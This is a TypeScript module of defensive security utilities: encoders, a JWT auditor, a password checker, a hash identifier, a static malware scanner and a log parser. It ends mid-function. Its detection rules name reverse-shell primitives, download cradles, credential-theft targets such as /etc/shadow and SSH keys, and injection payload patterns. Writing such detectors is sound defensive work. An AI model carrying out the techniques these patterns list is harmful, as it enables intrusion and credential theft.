// Pure, runtime-agnostic cybersecurity utilities shared across client, server, and tests.

export interface DecodedJWT {
  header: Record<string, unknown>;
  payload: Record<string, unknown>;
  signature: string;
  warnings: string[];
  status: "valid-format" | "expired" | "not-yet-valid" | "warning";
  expiresAt?: string;
  issuedAt?: string;
}

export interface PasswordAnalysis {
  strength: "Very Weak" | "Weak" | "Moderate" | "Strong" | "Very Strong";
  score: number;
  entropyBits: number;
  poolSize: number;
  crackTimeOnline: string;
  crackTimeOffline: string;
  checks: {
    length: boolean;
    uppercase: boolean;
    lowercase: boolean;
    numbers: boolean;
    special: boolean;
    notCommon: boolean;
  };
  warnings: string[];
}

export interface HashCandidate {
  algorithm: string;
  confidence: "High" | "Medium" | "Low";
  note: string;
}

export interface FileSignature {
  format: string;
  category: string;
  description: string;
  riskHint: "low" | "medium" | "high";
}

export interface YaraMatch {
  rule: string;
  severity: "low" | "medium" | "high" | "critical";
  category: string;
  matchedTerms: string[];
  description: string;
}

export interface StaticMalwareReport {
  fileName: string;
  sizeBytes: number;
  entropy: number;
  isPackedLikely: boolean;
  signature: FileSignature;
  riskScore: number;
  verdict: "Clean" | "Suspicious" | "High Risk" | "Critical";
  yaraMatches: YaraMatch[];
  extractedIndicators: {
    urls: string[];
    ipv4s: string[];
    domains: string[];
    emails: string[];
    base64Blobs: string[];
    suspiciousStrings: string[];
  };
  sampleStrings: string[];
}

export interface ForensicsEvent {
  id: number;
  timestamp: string;
  artifact: string;
  value: string;
  source: string;
  severity: "low" | "medium" | "high" | "critical";
}

export interface ForensicsSummary {
  totalLines: number;
  parsedEvents: ForensicsEvent[];
  uniqueIPs: string[];
  uniqueEmails: string[];
  uniqueURLs: string[];
  attackDetections: {
    type: string;
    count: number;
    severity: "medium" | "high" | "critical";
  }[];
  emailAuth?: {
    spf?: string;
    dkim?: string;
    dmarc?: string;
    from?: string;
    replyTo?: string;
    subject?: string;
    mismatchWarning: boolean;
  };
}

export interface IOCAnalysis {
  original: string;
  normalized: string;
  defanged: string;
  type:
    | "ipv4"
    | "ipv6"
    | "cidr"
    | "url"
    | "domain"
    | "email"
    | "md5"
    | "sha1"
    | "sha256"
    | "sha512"
    | "cve"
    | "unknown";
  scope: string;
  riskLevel: "info" | "low" | "medium" | "high";
  riskScore: number;
  findings: string[];
  mitreTechniques: { id: string; name: string; tactic: string }[];
  detectionRule: {
    format: string;
    rule: string;
  };
}

export interface SubnetResult {
  input: string;
  networkAddress: string;
  broadcastAddress: string;
  subnetMask: string;
  wildcardMask: string;
  prefix: number;
  firstHost: string;
  lastHost: string;
  totalAddresses: number;
  usableHosts: number;
  ipClass: string;
  scope: string;
  binaryMask: string;
  binaryNetwork: string;
}

export interface PortInfo {
  port: number;
  service: string;
  protocol: "TCP" | "UDP" | "TCP/UDP";
  risk: "low" | "medium" | "high" | "critical";
  summary: string;
  hardening: string;
}

export type EncodingFormat =
  | "base64"
  | "base64url"
  | "hex"
  | "url"
  | "double-url"
  | "rot13"
  | "binary"
  | "ps-utf16le";

// ---------- Base64 / Multi-Format Encoding ----------

const textEncoder = new TextEncoder();
const textDecoder = new TextDecoder();

function bytesToBinaryString(bytes: Uint8Array): string {
  let binary = "";
  for (let i = 0; i < bytes.length; i++) {
    binary += String.fromCharCode(bytes[i]);
  }
  return binary;
}

function binaryStringToBytes(binary: string): Uint8Array {
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) {
    bytes[i] = binary.charCodeAt(i);
  }
  return bytes;
}

export function encodeBase64(input: string): string {
  return btoa(bytesToBinaryString(textEncoder.encode(input)));
}

export function decodeBase64(input: string): string {
  const cleaned = input.replace(/\s+/g, "");
  if (!cleaned) return "";
  if (!/^[A-Za-z0-9+/]*={0,2}$/.test(cleaned) || cleaned.length % 4 === 1) {
    throw new Error("Invalid Base64 string");
  }
  const padded = cleaned.padEnd(
    cleaned.length + ((4 - (cleaned.length % 4)) % 4),
    "=",
  );
  return textDecoder.decode(binaryStringToBytes(atob(padded)));
}

export function encodeBase64Url(input: string): string {
  return encodeBase64(input)
    .replace(/\+/g, "-")
    .replace(/\//g, "_")
    .replace(/=+$/, "");
}

export function decodeBase64Url(input: string): string {
  const normalized = input.replace(/\s+/g, "").replace(/-/g, "+").replace(/_/g, "/");
  if (!normalized) return "";
  if (!/^[A-Za-z0-9+/]*={0,2}$/.test(normalized) || normalized.length % 4 === 1) {
    throw new Error("Invalid Base64URL string");
  }
  const padded = normalized.padEnd(
    normalized.length + ((4 - (normalized.length % 4)) % 4),
    "=",
  );
  return decodeBase64(padded);
}

export function encodeHex(input: string): string {
  return Array.from(textEncoder.encode(input))
    .map((b) => b.toString(16).padStart(2, "0"))
    .join(" ");
}

export function decodeHex(input: string): string {
  const clean = input.replace(/0x/gi, "").replace(/[^0-9a-fA-F]/g, "");
  if (!clean) return "";
  if (clean.length % 2 !== 0) {
    throw new Error("Hex string must contain an even number of hex digits");
  }
  const bytes = new Uint8Array(clean.length / 2);
  for (let i = 0; i < clean.length; i += 2) {
    bytes[i / 2] = parseInt(clean.slice(i, i + 2), 16);
  }
  return textDecoder.decode(bytes);
}

export function encodeRot13(input: string): string {
  return input.replace(/[a-zA-Z]/g, (char) => {
    const base = char <= "Z" ? 65 : 97;
    return String.fromCharCode(((char.charCodeAt(0) - base + 13) % 26) + base);
  });
}

export function encodeBinary(input: string): string {
  return Array.from(textEncoder.encode(input))
    .map((b) => b.toString(2).padStart(8, "0"))
    .join(" ");
}

export function decodeBinary(input: string): string {
  const tokens = input.trim().split(/\s+/).filter(Boolean);
  if (tokens.length === 0) return "";
  const bytes = new Uint8Array(tokens.length);
  for (let i = 0; i < tokens.length; i++) {
    if (!/^[01]{1,8}$/.test(tokens[i])) {
      throw new Error(`Invalid binary byte: "${tokens[i]}"`);
    }
    bytes[i] = parseInt(tokens[i], 2);
  }
  return textDecoder.decode(bytes);
}

export function encodePowerShellBase64(input: string): string {
  // PowerShell -EncodedCommand expects UTF-16LE bytes encoded in Base64.
  const bytes = new Uint8Array(input.length * 2);
  for (let i = 0; i < input.length; i++) {
    const code = input.charCodeAt(i);
    bytes[i * 2] = code & 0xff;
    bytes[i * 2 + 1] = (code >> 8) & 0xff;
  }
  return btoa(bytesToBinaryString(bytes));
}

export function transformEncoding(
  input: string,
  format: EncodingFormat,
  mode: "encode" | "decode",
): string {
  if (mode === "encode") {
    switch (format) {
      case "base64":
        return encodeBase64(input);
      case "base64url":
        return encodeBase64Url(input);
      case "hex":
        return encodeHex(input);
      case "url":
        return encodeURIComponent(input);
      case "double-url":
        return encodeURIComponent(encodeURIComponent(input));
      case "rot13":
        return encodeRot13(input);
      case "binary":
        return encodeBinary(input);
      case "ps-utf16le":
        return encodePowerShellBase64(input);
    }
  } else {
    switch (format) {
      case "base64":
        return decodeBase64(input);
      case "base64url":
        return decodeBase64Url(input);
      case "hex":
        return decodeHex(input);
      case "url":
        return decodeURIComponent(input);
      case "double-url":
        return decodeURIComponent(decodeURIComponent(input));
      case "rot13":
        return encodeRot13(input);
      case "binary":
        return decodeBinary(input);
      case "ps-utf16le": {
        const cleaned = input.replace(/\s+/g, "");
        if (!cleaned) return "";
        if (!/^[A-Za-z0-9+/]*={0,2}$/.test(cleaned) || cleaned.length % 4 === 1) {
          throw new Error("Invalid UTF-16LE Base64 string");
        }
        const padded = cleaned.padEnd(
          cleaned.length + ((4 - (cleaned.length % 4)) % 4),
          "=",
        );
        const binary = atob(padded);
        if (binary.length % 2 !== 0) {
          throw new Error("Invalid UTF-16LE Base64 byte length (must be even)");
        }
        let result = "";
        for (let i = 0; i < binary.length; i += 2) {
          result += String.fromCharCode(
            binary.charCodeAt(i) | (binary.charCodeAt(i + 1) << 8),
          );
        }
        return result;
      }
    }
  }
}

// ---------- JWT Decoder & Security Auditor ----------

export function decodeJWT(token: string, nowEpochSeconds = Math.floor(Date.now() / 1000)): DecodedJWT {
  const parts = token.trim().split(".");
  if (parts.length !== 3) {
    throw new Error("Invalid JWT format: expected 3 dot-separated Base64URL segments");
  }
  const headerRaw = decodeBase64Url(parts[0]);
  const payloadRaw = decodeBase64Url(parts[1]);

  let header: unknown;
  let payload: unknown;
  try {
    header = JSON.parse(headerRaw);
    payload = JSON.parse(payloadRaw);
  } catch {
    throw new Error("JWT header or payload is not valid JSON");
  }

  if (
    !header ||
    typeof header !== "object" ||
    Array.isArray(header) ||
    !payload ||
    typeof payload !== "object" ||
    Array.isArray(payload)
  ) {
    throw new Error("JWT header and payload must be JSON objects");
  }

  const hdr = header as Record<string, unknown>;
  const pld = payload as Record<string, unknown>;
  const signature = parts[2];
  const warnings: string[] = [];
  let status: DecodedJWT["status"] = "valid-format";

  const alg = typeof hdr.alg === "string" ? hdr.alg : "";
  if (!alg || alg.toLowerCase() === "none") {
    warnings.push("Critical: Algorithm is 'none' or missing — unsigned token can be forged.");
    status = "warning";
  } else if (!signature) {
    warnings.push("Critical: Missing signature segment on signed JWT.");
    status = "warning";
  } else if (/^HS\d+$/i.test(alg)) {
    warnings.push("Note: Symmetric HMAC signing requires a high-entropy secret (>= 256 bits) to resist brute-force.");
  }

  if ((hdr.jwk !== null && typeof hdr.jwk === "object") || typeof hdr.jku === "string") {
    warnings.push("Review: Header embeds jwk/jku — verify servers pin trusted keys and block SSRF.");
    status = "warning";
  }

  const MAX_DATE_MS = 8.64e15;
  const safeEpochToIso = (epochSeconds: number): string | undefined => {
    const ms = epochSeconds * 1000;
    if (!Number.isFinite(ms) || Math.abs(ms) > MAX_DATE_MS) return undefined;
    return new Date(ms).toISOString();
  };

  let expiresAt: string | undefined;
  let issuedAt: string | undefined;

  if (typeof pld.iat === "number" && Number.isFinite(pld.iat)) {
    issuedAt = safeEpochToIso(pld.iat);
    if (!issuedAt) {
      warnings.push("Claim 'iat' is out of valid timestamp range.");
    }
  }

  if (typeof pld.exp === "number" && Number.isFinite(pld.exp)) {
    expiresAt = safeEpochToIso(pld.exp);
    if (!expiresAt) {
      warnings.push("Claim 'exp' is out of valid timestamp range.");
      if (status === "valid-format") status = "warning";
    } else if (pld.exp <= nowEpochSeconds) {
      warnings.push("Token is expired (exp claim is in the past).");
      status = "expired";
    } else if (typeof pld.iat === "number" && pld.exp - pld.iat > 60 * 60 * 24 * 30) {
      warnings.push("Token lifetime exceeds 30 days — consider shorter TTL with refresh rotation.");
    }
  } else {
    warnings.push("Missing 'exp' claim — non-expiring tokens increase blast radius if leaked.");
  }

  if (typeof pld.nbf === "number" && Number.isFinite(pld.nbf) && pld.nbf > nowEpochSeconds) {
    warnings.push("Token is not yet valid ('nbf' claim is in the future).");
    if (status === "valid-format") status = "not-yet-valid";
  }

  return {
    header: hdr,
    payload: pld,
    signature,
    warnings,
    status,
    expiresAt,
    issuedAt,
  };
}

// ---------- Password Entropy & Auditor ----------

const COMMON_PASSWORDS = new Set([
  "password",
  "password1",
  "password123",
  "p@ssw0rd",
  "p@ssword",
  "123456",
  "12345678",
  "123456789",
  "qwerty",
  "qwerty123",
  "admin",
  "admin123",
  "letmein",
  "welcome",
  "monkey",
  "dragon",
  "iloveyou",
  "abc123",
  "master",
  "trustno1",
  "sunshine",
]);

function formatCrackDuration(seconds: number): string {
  if (!Number.isFinite(seconds) || seconds < 1) return "Instant";
  if (seconds < 60) return `${Math.round(seconds)} seconds`;
  if (seconds < 3600) return `${Math.round(seconds / 60)} minutes`;
  if (seconds < 86400) return `${Math.round(seconds / 3600)} hours`;
  if (seconds < 31557600) return `${Math.round(seconds / 86400)} days`;
  const years = seconds / 31557600;
  if (years < 1_000) return `${Math.round(years)} years`;
  if (years < 1_000_000) return `${Math.round(years / 1_000)}K years`;
  if (years < 1_000_000_000) return `${Math.round(years / 1_000_000)}M years`;
  return "Centuries+";
}

export function checkPasswordStrength(password: string): PasswordAnalysis {
  const lower = password.toLowerCase();
  const hasLower = /[a-z]/.test(password);
  const hasUpper = /[A-Z]/.test(password);
  const hasNumbers = /\d/.test(password);
  const hasSpecial = /[^a-zA-Z0-9]/.test(password);
  const notCommon =
    password.length > 0 && !COMMON_PASSWORDS.has(lower);

  let poolSize = 0;
  if (hasLower) poolSize += 26;
  if (hasUpper) poolSize += 26;
  if (hasNumbers) poolSize += 10;
  if (hasSpecial) poolSize += 33;

  let entropyBits = poolSize > 0 ? password.length * Math.log2(poolSize) : 0;
  const warnings: string[] = [];

  if (!notCommon) {
    warnings.push("Matches a widely breached/common password.");
    entropyBits = Math.min(entropyBits, 18);
  }
  if (/(.)\1{2,}/.test(password)) {
    warnings.push("Contains repeated characters (e.g. 'aaa' or '111').");
    entropyBits = Math.max(0, entropyBits - 10);
  }
  if (
    /(012|123|234|345|456|567|678|789|abc|bcd|cde|qwe|wer|ert|asd|sdf|zxc)/i.test(
      password,
    )
  ) {
    warnings.push("Contains predictable keyboard or sequential pattern.");
    entropyBits = Math.max(0, entropyBits - 12);
  }
  if (password.length > 0 && password.length < 12) {
    warnings.push("Shorter than 12 characters — NIST & OWASP recommend 12–16+.");
  }

  entropyBits = Math.round(entropyBits * 10) / 10;
  const keyspace = Math.pow(2, Math.min(entropyBits, 128));
  const crackTimeOnline = formatCrackDuration(keyspace / 2 / 10); // 10 guesses/sec throttled
  const crackTimeOffline = formatCrackDuration(keyspace / 2 / 100_000_000_000); // 100 GH/s GPU rig

  let strength: PasswordAnalysis["strength"] = "Very Weak";
  if (!notCommon || entropyBits < 28 || password.length < 6) {
    strength = "Very Weak";
  } else if (entropyBits < 42 || password.length < 8) {
    strength = "Weak";
  } else if (entropyBits < 60) {
    strength = "Moderate";
  } else if (entropyBits < 82) {
    strength = "Strong";
  } else {
    strength = "Very Strong";
  }

  const score = Math.max(0, Math.min(100, Math.round((entropyBits / 96) * 100)));

  return {
    strength,
    score,
    entropyBits,
    poolSize,
    crackTimeOnline,
    crackTimeOffline,
    checks: {
      length: password.length >= 12,
      uppercase: hasUpper,
      lowercase: hasLower,
      numbers: hasNumbers,
      special: hasSpecial,
      notCommon,
    },
    warnings,
  };
}

// ---------- Hash Identifier ----------

export function identifyHash(input: string): HashCandidate[] {
  const hash = input.trim();
  if (!hash) return [];
  const results: HashCandidate[] = [];

  if (/^\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}$/.test(hash)) {
    results.push({ algorithm: "bcrypt", confidence: "High", note: "Blowfish adaptive password hash" });
  } else if (/^\$argon2(id|i|d)\$/.test(hash)) {
    results.push({ algorithm: "Argon2", confidence: "High", note: "Memory-hard modern password KDF" });
  } else if (/^\$pbkdf2-/.test(hash)) {
    results.push({ algorithm: "PBKDF2", confidence: "High", note: "Iterated key derivation format" });
  } else if (/^[a-fA-F0-9]+$/.test(hash)) {
    switch (hash.length) {
      case 32:
        results.push({ algorithm: "MD5", confidence: "High", note: "128-bit digest (legacy, collision-vulnerable)" });
        results.push({ algorithm: "NTLM", confidence: "Medium", note: "Windows MD4-based password hash" });
        break;
      case 40:
        results.push({ algorithm: "SHA-1", confidence: "High", note: "160-bit digest (deprecated for signatures)" });
        results.push({ algorithm: "RIPEMD-160", confidence: "Low", note: "160-bit cryptographic hash" });
        break;
      case 56:
        results.push({ algorithm: "SHA-224", confidence: "High", note: "224-bit truncated SHA-2 digest" });
        break;
      case 64:
        results.push({ algorithm: "SHA-256", confidence: "High", note: "256-bit SHA-2 standard digest" });
        results.push({ algorithm: "SHA3-256", confidence: "Medium", note: "Keccak sponge 256-bit digest" });
        results.push({ algorithm: "BLAKE2s", confidence: "Low", note: "High-speed 256-bit hash" });
        break;
      case 96:
        results.push({ algorithm: "SHA-384", confidence: "High", note: "384-bit SHA-2 digest" });
        break;
      case 128:
        results.push({ algorithm: "SHA-512", confidence: "High", note: "512-bit SHA-2 digest" });
        results.push({ algorithm: "SHA3-512", confidence: "Medium", note: "Keccak sponge 512-bit digest" });
        results.push({ algorithm: "Whirlpool", confidence: "Low", note: "512-bit ISO hash" });
        break;
      default:
        results.push({ algorithm: "Unknown Hex Digest", confidence: "Low", note: `${hash.length * 4}-bit hex value` });
    }
  } else {
    results.push({ algorithm: "Unrecognized format", confidence: "Low", note: "Not a standard hex or modular crypt hash" });
  }

  return results;
}

// ---------- Static Malware Analysis (Real Byte/Entropy/YARA-Style Engine) ----------

export function calculateShannonEntropy(bytes: Uint8Array): number {
  if (bytes.length === 0) return 0;
  const freq = new Uint32Array(256);
  for (let i = 0; i < bytes.length; i++) {
    freq[bytes[i]]++;
  }
  let entropy = 0;
  for (let i = 0; i < 256; i++) {
    if (freq[i] === 0) continue;
    const p = freq[i] / bytes.length;
    entropy -= p * Math.log2(p);
  }
  return Math.round(entropy * 100) / 100;
}

export function detectFileSignature(bytes: Uint8Array, fileName = ""): FileSignature {
  const b = bytes;
  const startsWith = (sig: number[]) =>
    b.length >= sig.length && sig.every((val, idx) => b[idx] === val);

  if (startsWith([0x4d, 0x5a])) {
    return { format: "PE / MZ Executable", category: "Binary", description: "Windows DOS/PE executable or DLL", riskHint: "high" };
  }
  if (startsWith([0x7f, 0x45, 0x4c, 0x46])) {
    return { format: "ELF Binary", category: "Binary", description: "Linux/Unix executable or shared library", riskHint: "high" };
  }
  if (
    startsWith([0xfe, 0xed, 0xfa, 0xce]) ||
    startsWith([0xfe, 0xed, 0xfa, 0xcf]) ||
    startsWith([0xcf, 0xfa, 0xed, 0xfe])
  ) {
    return { format: "Mach-O Binary", category: "Binary", description: "macOS/iOS native executable", riskHint: "high" };
  }
  if (startsWith([0x25, 0x50, 0x44, 0x46])) {
    return { format: "PDF Document", category: "Document", description: "Portable Document Format (inspect for JS/OpenAction)", riskHint: "medium" };
  }
  if (startsWith([0x50, 0x4b, 0x03, 0x04])) {
    return { format: "ZIP / Office / JAR Archive", category: "Archive", description: "Compressed archive container (DOCX/XLSX/JAR/APK)", riskHint: "medium" };
  }
  if (startsWith([0x1f, 0x8b])) {
    return { format: "GZIP Archive", category: "Archive", description: "GNU zip compressed data", riskHint: "low" };
  }
  if (startsWith([0x89, 0x50, 0x4e, 0x47])) {
    return { format: "PNG Image", category: "Media", description: "Portable Network Graphics image", riskHint: "low" };
  }
  if (startsWith([0xff, 0xd8, 0xff])) {
    return { format: "JPEG Image", category: "Media", description: "JPEG compressed raster image", riskHint: "low" };
  }
  if (startsWith([0x53, 0x51, 0x4c, 0x69, 0x74, 0x65])) {
    return { format: "SQLite Database", category: "Data", description: "Embedded SQLite 3 database file", riskHint: "low" };
  }
  if (startsWith([0x23, 0x21])) {
    return { format: "Executable Script (Shebang)", category: "Script", description: "Unix shell, Python, or Node script", riskHint: "medium" };
  }

  const ext = fileName.toLowerCase().split(".").pop() || "";
  if (["ps1", "bat", "vbs", "hta", "cmd", "js", "py", "sh"].includes(ext)) {
    return { format: `Script (.${ext})`, category: "Script", description: "Plaintext script source artifact", riskHint: "medium" };
  }
  return { format: "Plaintext / Unknown", category: "Text", description: "ASCII/UTF-8 text or unclassified binary", riskHint: "low" };
}

export function extractStrings(bytes: Uint8Array, minLength = 5, maxCount = 200): string[] {
  const results: string[] = [];
  let current = "";
  for (let i = 0; i < bytes.length; i++) {
    const ch = bytes[i];
    if (ch >= 32 && ch <= 126) {
      current += String.fromCharCode(ch);
    } else {
      if (current.length >= minLength) {
        results.push(current);
        if (results.length >= maxCount) return results;
      }
      current = "";
    }
  }
  if (current.length >= minLength && results.length < maxCount) {
    results.push(current);
  }
  return results;
}

const YARA_STYLE_RULES: {
  rule: string;
  severity: YaraMatch["severity"];
  category: string;
  description: string;
  patterns: RegExp[];
}[] = [
  {
    rule: "PS_Encoded_Execution",
    severity: "critical",
    category: "Execution",
    description: "PowerShell encoded command or hidden execution flags detected.",
    patterns: [/-enc(?:odedcommand)?\b/i, /frombase64string/i, /iex\s*\(/i, /invoke-expression/i, /-windowstyle\s+hidden/i],
  },
  {
    rule: "WinAPI_Process_Injection",
    severity: "critical",
    category: "Defense Evasion",
    description: "Windows memory allocation/thread injection APIs referenced.",
    patterns: [/VirtualAlloc(?:Ex)?/i, /WriteProcessMemory/i, /CreateRemoteThread/i, /NtUnmapViewOfSection/i, /SetWindowsHookEx/i],
  },
  {
    rule: "Suspicious_Persistence",
    severity: "high",
    category: "Persistence",
    description: "Startup registry keys, cron manipulation, or scheduled task creation.",
    patterns: [/CurrentVersion\\Run/i, /schtasks\s+\/create/i, /crontab\s+-/i, /systemctl\s+enable/i, /HKLM\\Software/i],
  },
  {
    rule: "Reverse_Shell_Primitive",
    severity: "critical",
    category: "Command & Control",
    description: "Interactive socket redirection or netcat/python shell primitives.",
    patterns: [/\/dev\/tcp\//i, /nc\s+-[a-z]*e\b/i, /socket\.connect/i, /subprocess\.call\s*\(/i, /pty\.spawn/i],
  },
  {
    rule: "Download_Cradle",
    severity: "high",
    category: "Delivery",
    description: "Remote payload retrieval commands (curl, wget, certutil, WebClient).",
    patterns: [/DownloadString/i, /DownloadFile/i, /certutil\s+-urlcache/i, /curl\s+[^\n]*\|\s*(sh|bash)/i, /wget\s+[^\n]*-O-/i],
  },
  {
    rule: "Dynamic_Eval_Obfuscation",
    severity: "medium",
    category: "Obfuscation",
    description: "Dynamic code execution or runtime string decoding primitives.",
    patterns: [/\beval\s*\(/i, /\bexec\s*\(/i, /atob\s*\(/i, /base64\.b64decode/i, /charCodeAt/i],
  },
  {
    rule: "Credential_Access_Indicators",
    severity: "high",
    category: "Credential Access",
    description: "References to credential stores, SSH keys, or LSASS dumping.",
    patterns: [/mimikatz/i, /sekurlsa/i, /lsass\.exe/i, /\/etc\/shadow/i, /\.ssh\/id_rsa/i],
  },
];

export function analyzeMalwareSample(bytes: Uint8Array, fileName = "sample.bin"): StaticMalwareReport {
  const entropy = calculateShannonEntropy(bytes);
  const signature = detectFileSignature(bytes, fileName);
  const isPackedLikely = entropy >= 7.2 && bytes.length >= 128;
  const fullText = textDecoder.decode(bytes.slice(0, Math.min(bytes.length, 250_000)));
  const sampleStrings = extractStrings(bytes, 6, 80);

  const urls = Array.from(new Set(fullText.match(/https?:\/\/[^\s"'<>)\]]+/gi) || [])).slice(0, 15);
  const ipv4s = Array.from(
    new Set(
      (fullText.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g) || []).filter(
        (ip) => ip !== "0.0.0.0",
      ),
    ),
  ).slice(0, 15);
  const emails = Array.from(new Set(fullText.match(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g) || [])).slice(0, 10);
  const domains = Array.from(
    new Set(
      urls
        .map((u) => {
          try {
            return new URL(u).hostname;
          } catch {
            return "";
          }
        })
        .filter(Boolean),
    ),
  ).slice(0, 15);
  const base64Blobs = Array.from(
    new Set(fullText.match(/[A-Za-z0-9+/]{32,}={0,2}/g) || []),
  ).slice(0, 6);

  const yaraMatches: YaraMatch[] = [];
  const suspiciousStringsSet = new Set<string>();

  for (const rule of YARA_STYLE_RULES) {
    const matchedTerms: string[] = [];
    for (const pattern of rule.patterns) {
      const m = fullText.match(pattern);
      if (m) {
        matchedTerms.push(m[0]);
        suspiciousStringsSet.add(m[0]);
      }
    }
    if (matchedTerms.length > 0) {
      yaraMatches.push({
        rule: rule.rule,
        severity: rule.severity,
        category: rule.category,
        matchedTerms,
        description: rule.description,
      });
    }
  }

  let riskScore = 0;
  if (signature.riskHint === "high") riskScore += 15;
  else if (signature.riskHint === "medium") riskScore += 8;
  if (isPackedLikely) riskScore += 22;
  else if (entropy >= 6.4 && bytes.length >= 128) riskScore += 8;

  for (const match of yaraMatches) {
    if (match.severity === "critical") riskScore += 28;
    else if (match.severity === "high") riskScore += 18;
    else if (match.severity === "medium") riskScore += 10;
    else riskScore += 5;
  }
  if (urls.length > 0) riskScore += 6;
  if (base64Blobs.length > 0) riskScore += 8;
  riskScore = Math.min(100, riskScore);

  let verdict: StaticMalwareReport["verdict"] = "Clean";
  if (riskScore >= 75) verdict = "Critical";
  else if (riskScore >= 45) verdict = "High Risk";
  else if (riskScore >= 20) verdict = "Suspicious";

  return {
    fileName,
    sizeBytes: bytes.length,
    entropy,
    isPackedLikely,
    signature,
    riskScore,
    verdict,
    yaraMatches,
    extractedIndicators: {
      urls,
      ipv4s,
      domains,
      emails,
      base64Blobs,
      suspiciousStrings: Array.from(suspiciousStringsSet).slice(0, 20),
    },
    sampleStrings,
  };
}

// ---------- Digital Forensics Log & Header Parser ----------

const ATTACK_SIGNATURES: {
  type: string;
  severity: "medium" | "high" | "critical";
  regex: RegExp;
}[] = [
  { type: "SQL Injection Probe", severity: "critical", regex: /(union\s+select|or\s+1\s*=\s*1|sleep\s*\(|information_schema|%27.*--)/i },
  { type: "Cross-Site Scripting (XSS)", severity: "high", regex: /(<script|%3cscript|onerror\s*=|javascript:)/i },
  { type: "Path Traversal", severity: "high", regex: /(\.\.\/|\.\.\\|%2e%2e%2f|\/etc\/passwd|win\.ini)/i },
  { type: "Command Injection", severity: "critical", regex: /(;\s*(cat|ls|id|whoami|wget|curl|nc)\b|\$\([^)]+\)|`[^`]+`)/i },
  { type: "SSH Brute-Force / Auth Failure", severity: "medium", regex: /(failed password|authentication failure|invalid user)/i },
  { type: "Privilege Escalation / Sudo", severity: "high", regex: /(sudo:.*COMMAND=|useradd|usermod -aG sudo|chmod \+s)/i },
];

export function parseForensicsLogs(rawText: string): ForensicsSummary {
  const lines = rawText.split(/\r?\n/).filter((l) => l.trim().length > 0);
  const events: ForensicsEvent[] = [];
  const ipSet = new Set<string>();
  const emailSet = new Set<string>();
  const urlSet = new Set<string>();
  const attackCounts = new Map<string, { count: number; severity: "medium" | "high" | "critical" }>();

  let idCounter = 1;
  let looksLikeEmail = false;
  let emailFrom = "";
  let emailReplyTo = "";
  let emailSubject = "";
  let emailSpf = "";
  let emailDkim = "";
  let emailDmarc = "";

  for (const line of lines) {
    const lower = line.toLowerCase();
    if (lower.startsWith("from:")) {
      looksLikeEmail = true;
      emailFrom = line.slice(5).trim();
    } else if (lower.startsWith("reply-to:")) {
      looksLikeEmail = true;
      emailReplyTo = line.slice(9).trim();
    } else if (lower.startsWith("subject:")) {
      looksLikeEmail = true;
      emailSubject = line.slice(8).trim();
    } else if (lower.includes("spf=")) {
      looksLikeEmail = true;
      const m = line.match(/spf=([a-z]+)/i);
      if (m) emailSpf = m[1].toLowerCase();
    }
    if (lower.includes("dkim=")) {
      const m = line.match(/dkim=([a-z]+)/i);
      if (m) emailDkim = m[1].toLowerCase();
    }
    if (lower.includes("dmarc=")) {
      const m = line.match(/dmarc=([a-z]+)/i);
      if (m) emailDmarc = m[1].toLowerCase();
    }

    const tsMatch =
      line.match(/\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:Z|[+-]\d{2}:?\d{2})?/) ||
      line.match(/\[(\d{2}\/[A-Za-z]{3}\/\d{4}:\d{2}:\d{2}:\d{2}[^\]]*)\]/) ||
      line.match(/^([A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})/);
    const timestamp = tsMatch ? (tsMatch[1] || tsMatch[0]) : "Undated";

    const lineIps = line.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g) || [];
    lineIps.forEach((ip) => ipSet.add(ip));

    const lineEmails = line.match(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g) || [];
    lineEmails.forEach((em) => emailSet.add(em));

    const lineUrls = line.match(/https?:\/\/[^\s"'<>]+/gi) || [];
    lineUrls.forEach((u) => urlSet.add(u));

    let inspectText = line;
    if (/%[0-9a-fA-F]{2}/.test(line)) {
      try {
        inspectText = `${line}\n${decodeURIComponent(line.replace(/\+/g, " "))}`;
      } catch {
        inspectText = line;
      }
    }

    let matchedAttack = false;
    for (const sig of ATTACK_SIGNATURES) {
      if (sig.regex.test(inspectText)) {
        matchedAttack = true;
        const prev = attackCounts.get(sig.type);
        attackCounts.set(sig.type, {
          count: (prev?.count || 0) + 1,
          severity: sig.severity,
        });
        events.push({
          id: idCounter++,
          timestamp,
          artifact: sig.type,
          value: line.slice(0, 180),
          source: lineIps[0] || "log-stream",
          severity: sig.severity,
        });
      }
    }

    if (!matchedAttack && (lineIps.length > 0 || lineUrls.length > 0 || lower.startsWith("received:"))) {
      events.push({
        id: idCounter++,
        timestamp,
        artifact: lower.startsWith("received:") ? "SMTP Relay Hop" : lineUrls.length > 0 ? "URL Reference" : "Network Activity",
        value: line.slice(0, 180),
        source: lineIps[0] || "artifact",
        severity: "low",
      });
    }
  }

  const fromDomain = emailFrom.match(/@([a-zA-Z0-9.-]+)/)?.[1]?.toLowerCase() || "";
  const replyDomain = emailReplyTo.match(/@([a-zA-Z0-9.-]+)/)?.[1]?.toLowerCase() || "";
  const mismatchWarning = Boolean(fromDomain && replyDomain && fromDomain !== replyDomain);

  return {
    totalLines: lines.length,
    parsedEvents: events.slice(0, 200),
    uniqueIPs: Array.from(ipSet),
    uniqueEmails: Array.from(emailSet),
    uniqueURLs: Array.from(urlSet),
    attackDetections: Array.from(attackCounts.entries()).map(([type, v]) => ({
      type,
      count: v.count,
      severity: v.severity,
    })),
    emailAuth: looksLikeEmail
      ? {
          from: emailFrom || undefined,
          replyTo: emailReplyTo || undefined,
          subject: emailSubject || undefined,
          spf: emailSpf || undefined,
          dkim: emailDkim || undefined,
          dmarc: emailDmarc || undefined,
          mismatchWarning,
        }
      : undefined,
  };
}

// ---------- Threat Intel IOC Classifier & Defanger ----------

export function defangIOC(ioc: string): string {
  return ioc
    .replace(/^https:\/\//i, "hxxps://")
    .replace(/^http:\/\//i, "hxxp://")
    .replace(/\./g, "[.]")
    .replace(/@/g, "[@]");
}

export function refangIOC(ioc: string): string {
